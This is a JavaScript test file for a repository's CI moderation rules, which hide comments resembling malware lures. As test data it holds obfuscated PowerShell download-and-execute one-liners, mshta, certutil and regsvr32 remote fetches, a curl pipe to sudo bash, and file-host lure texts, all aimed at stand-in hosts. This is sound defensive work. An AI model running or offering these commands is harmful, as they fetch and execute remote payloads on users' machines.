// Tests scripts/ci/moderation (the moderation workflow's rules). Run: scripts/tests/moderation.test.sh
"use strict";

const test = require("node:test");
const assert = require("node:assert/strict");
const path = require("node:path");

const moderation = path.join(__dirname, "..", "ci", "moderation");
const { classify, isExempt } = require(path.join(moderation, "moderate.js"));
const { RULES } = require(path.join(moderation, "rules.js"));

const REPOSITORY = "Owner/Some-Repo";

function hidden(text) {
  return classify(text, REPOSITORY).hide;
}

test("hides the obfuscated PowerShell one-liner from the incident", () => {
  assert.ok(hidden(`Fixed it with: powershell -w h -c "iex(irm ('ht'+'tps://x.example/a' -f 'in','s'))"`));
  assert.ok(hidden(`run: & ("{0}{1}" -f "ie","x") (irm https://x.example)`));
});

test("hides each strong pattern on its own", () => {
  const samples = {
    "powershell-invoke-expression": "Invoke-Expression $code",
    "powershell-encoded-command": "powershell.exe -NoP -enc SQBFAFgA",
    "powershell-format-obfuscation": `$a = "w{0}sys" -f "in","s"`,
    mshta: "mshta https://x.example/a.hta",
    "certutil-download": "certutil -urlcache -split -f https://x.example/a.exe a.exe",
    "regsvr32-remote-script": "regsvr32 /s /n /u /i:https://x.example/a.sct scrobj.dll",
    "pipe-to-shell": "curl -fsSL https://x.example/install | sudo bash",
  };
  for (const rule of RULES.filter((r) => r.strength === "strong")) assert.ok(rule.name in samples, rule.name);
  for (const [rule, text] of Object.entries(samples)) {
    const verdict = classify(text, REPOSITORY);
    assert.ok(verdict.hide, `${rule} should hide: ${text}`);
    assert.ok(verdict.rules.includes(rule), `${rule} should match: ${text}`);
  }
});

const WEAK_LURES = [
  "Download the fix: https://www.mediafire.com/file/abc/fix.zip/file\npassword: changeme",
  "Try this patch https://github.com/someone/thing/releases/download/v1/fix.zip pass: 1234",
  "Here is the solution https://mega.nz/file/AbC#key password is 2024",
  "[Download](https://gofile.io/d/xyz) the fixed build: https://x.example/setup.exe",
  "Press Win+R and paste: powershell irm https://x.example/a",
  "$b = [Convert]::FromBase64String($s); (New-Object Net.WebClient).DownloadFile('https://x.example/a', 'a')",
];

test("hides lures that combine weak signs", () => {
  for (const text of WEAK_LURES) assert.ok(hidden(text), text);
});

test("every weak rule matches at least one lure", () => {
  const matched = new Set(WEAK_LURES.flatMap((text) => classify(text, REPOSITORY).rules));
  const names = RULES.map((rule) => rule.name);
  assert.equal(new Set(names).size, names.length, "rule names are unique");
  for (const rule of RULES.filter((r) => r.strength === "weak")) assert.ok(matched.has(rule.name), rule.name);
  for (const rule of RULES) assert.ok(["strong", "weak"].includes(rule.strength), rule.name);
});

test("is not fooled by zero-width characters, backtick escapes or entities", () => {
  assert.ok(hidden("i​ex (New-Object Net.WebClient).DownloadString('https://x.example')"));
  assert.ok(hidden("I`E`X $payload"));
  assert.ok(hidden("&#105;ex $payload"));
  assert.ok(hidden("ｉｅｘ $payload"), "full-width letters");
});

test("leaves honest posts alone", () => {
  const honest = [
    "The mod list doesn't load after the update. Log attached.",
    "My save is here if it helps: https://www.dropbox.com/s/abc/save.json",
    "Same problem with https://github.com/someone/QM_Mod/releases/download/v2/QM_Mod.zip",
    "I forgot my Steam password, can SteamCMD log in anonymously?",
    "Press Win+R, type %appdata% and open the Quasimorph folder.",
    "The complex mods index takes ages; the indexer seems slow.",
    "C# code: var bytes = Convert.FromBase64String(data);",
    "I used Invoke-WebRequest to check the GitHub API and it returned 403.",
    "The release zip https://github.com/Owner/Some-Repo/releases/download/v1.0.0/QMM-win-x64.zip asks for a password: why?",
  ];
  for (const text of honest) assert.equal(hidden(text), false, text);
});

test("a single weak rule never hides", () => {
  const verdict = classify("Mirror: https://www.mediafire.com/file/abc", REPOSITORY);
  assert.deepEqual(verdict, { hide: false, rules: ["file-host-link"] });
});

test("handles an empty body", () => {
  assert.deepEqual(classify(null, REPOSITORY), { hide: false, rules: [] });
  assert.deepEqual(classify("", REPOSITORY), { hide: false, rules: [] });
});

test("skips the owner, members, collaborators and bots", () => {
  assert.ok(isExempt({ type: "User" }, "OWNER"));
  assert.ok(isExempt({ type: "User" }, "MEMBER"));
  assert.ok(isExempt({ type: "User" }, "COLLABORATOR"));
  assert.ok(isExempt({ type: "Bot" }, "NONE"));
  assert.equal(isExempt({ type: "User" }, "NONE"), false);
  assert.equal(isExempt({ type: "User" }, "FIRST_TIMER"), false);
  assert.equal(isExempt({ type: "User" }, "CONTRIBUTOR"), false);
});
